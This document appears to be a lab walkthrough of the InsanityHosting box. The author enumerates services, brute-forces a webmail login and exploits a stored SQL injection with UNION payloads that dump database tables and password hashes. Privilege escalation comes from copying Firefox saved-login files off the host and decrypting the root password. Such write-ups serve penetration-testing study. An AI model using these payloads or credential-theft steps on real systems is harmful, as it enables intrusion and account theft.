# InsanityHosting

## Enumeration&#x20;

### Nmap scan&#x20;

```
PORT   STATE SERVICE REASON         VERSION
21/tcp open  ftp     syn-ack ttl 61 vsftpd 3.0.2
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_Can't get directory listing: ERROR
| ftp-syst: 
|   STAT: 
| FTP server status:
|      Connected to ::ffff:192.168.45.182
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      At session startup, client count was 3
|      vsFTPd 3.0.2 - secure, fast, stable
|_End of status
22/tcp open  ssh     syn-ack ttl 61 OpenSSH 7.4 (protocol 2.0)
| ssh-hostkey: 
|   2048 85:46:41:06:da:83:04:01:b0:e4:1f:9b:7e:8b:31:9f (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDQtHmxxtG4ltyiTASYo7IAAQVLqSkanJ2TSG695Ta5sMaS5eixyvA8ogIMPtXm/iaHRxvCE6I+gxzUpmMD59NpmkAAPW4o0WXXMz0PDxCgUg+sYljlppG91mLyqjghPxygAbhUC4PjezCNtOV9WiiL25Nyb0BpefsFU/BT7bM0NYX3EEdvabDTe/WfE5gKG+GBj6/SOKsFa95bq6xEQrmbj96LieChT0iIkDvaAas6HBf7GPk1kVeLFAU45twWTGNEXpF0a8I+0TdXDp7tD0Gzh2DNWJE/O6c8PJ3jV6WBXXmT353S9FYzki/OxDMaGVAUZtFnSCGzxKVj5YqSWyU7
|   256 e4:9c:b1:f2:44:f1:f0:4b:c3:80:93:a9:5d:96:98:d3 (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBNRt3iEQF7T82T4vCGDn0qlm9hGE/D2Mzc0UTo01QD0P+6xeY2fs+0/pOuKrA+qbxHmhO5Zn/XvNgx+ay6PYbBI=
|   256 65:cf:b4:af:ad:86:56:ef:ae:8b:bf:f2:f0:d9:be:10 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAV1K1EGNhrsQyVvPZ1zVegZIPxuXbZXoK/EU9UAjLrp
80/tcp open  http    syn-ack ttl 61 Apache httpd 2.4.6 ((CentOS) PHP/7.2.33)
|_http-title: Insanity - UK and European Servers
|_http-favicon: Unknown favicon MD5: F563215CE087F2F0E494D75B81E07321
|_http-server-header: Apache/2.4.6 (CentOS) PHP/7.2.33
| http-methods: 
|   Supported Methods: POST OPTIONS GET HEAD TRACE
|_  Potentially risky methods: TRACE
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
```

### Port 80 - HTTP

Directory brute-forcing revealed several significant directory paths.

<figure><img src="../.gitbook/assets/image (720).png" alt=""><figcaption></figcaption></figure>

* `/webmail` → redirects to a SquirrelMail v1.4.22 instance.
* `/news` → contains a post acknowledging a contributor by the name `otis`, disclosing a potential valid username.

<figure><img src="../.gitbook/assets/image (721).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../.gitbook/assets/image (723).png" alt=""><figcaption></figcaption></figure>

Since I now had a valid username (`otis`), I tried brute-forcing the password on the SquirrelMail login page and got a hit.

<figure><img src="../.gitbook/assets/image (724).png" alt=""><figcaption></figcaption></figure>



Since credential reuse is common, I tried the same `otis` credentials on `/monitoring` and they worked there too, giving me access beyond just the webmail.

<figure><img src="../.gitbook/assets/image (725).png" alt=""><figcaption></figcaption></figure>

#### Stored sql injection attack&#x20;

The "Add New Server" feature in the monitoring application failed to sanitize the `Name` parameter, allowing SQL injection. Testing with the payload `test" OR 1=1#` confirmed the input was stored and reflected unescaped both in the server list and in automated email reports sent to the `otis` account via SquirrelMail indicating a stored SQL injection vulnerability in the monitoring component.

#### sql injection commands&#x20;

```
test" or 1=1#
test" UNION ALL SELECT 1,2,3,4#
test" UNION SELECT 1,table_name 3,4 from information_schema.tables#

looking for all tables, this gives database.table_name
test" UNION SELECT 1,concat(table_schema,".",table_name),null,null from information_schema.tables#


identifying the column name 
test" UNION SELECT 1,column_name,null,null from information_schema.columns where table_name  = 'users'#

```

<figure><img src="../.gitbook/assets/image (727).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../.gitbook/assets/image (728).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../.gitbook/assets/image (729).png" alt=""><figcaption></figcaption></figure>

not able to crack the hashes so moved on with another user table which is located in mysql.user

<figure><img src="../.gitbook/assets/image (731).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../.gitbook/assets/image (732).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../.gitbook/assets/image (733).png" alt=""><figcaption></figcaption></figure>

Cracked the password with the help of cracstation



<figure><img src="../.gitbook/assets/image (734).png" alt=""><figcaption></figcaption></figure>



### Port 22 - SSH&#x20;

Authenticated as user elliot and found local.txt in users home directory&#x20;

<figure><img src="../.gitbook/assets/image (735).png" alt=""><figcaption></figcaption></figure>

### Privilege Escalation&#x20;

Discovered a `.mozilla` Firefox profile directory containing saved login data. Firefox stores encrypted credentials across three files: `logins.json` (the encrypted username/password entries), `key4.db` (the encryption key database), and `cert9.db` (certificate store). I transferred all three to my local machine with `scp` to decrypt them offline

#### scp usage to download files&#x20;

```
scp USER@REMOTE_IP:/remote/file/path /local/destination/
```



<figure><img src="../.gitbook/assets/image (738).png" alt=""><figcaption></figcaption></figure>

Using `firefox_decrypt`, I was able to recover the root password from the saved credentials, and authenticated as root .

#### firefox-decrypt - [https://github.com/unode/firefox\_decrypt](https://github.com/unode/firefox_decrypt)

<figure><img src="../.gitbook/assets/image (739).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../.gitbook/assets/image (740).png" alt=""><figcaption></figcaption></figure>

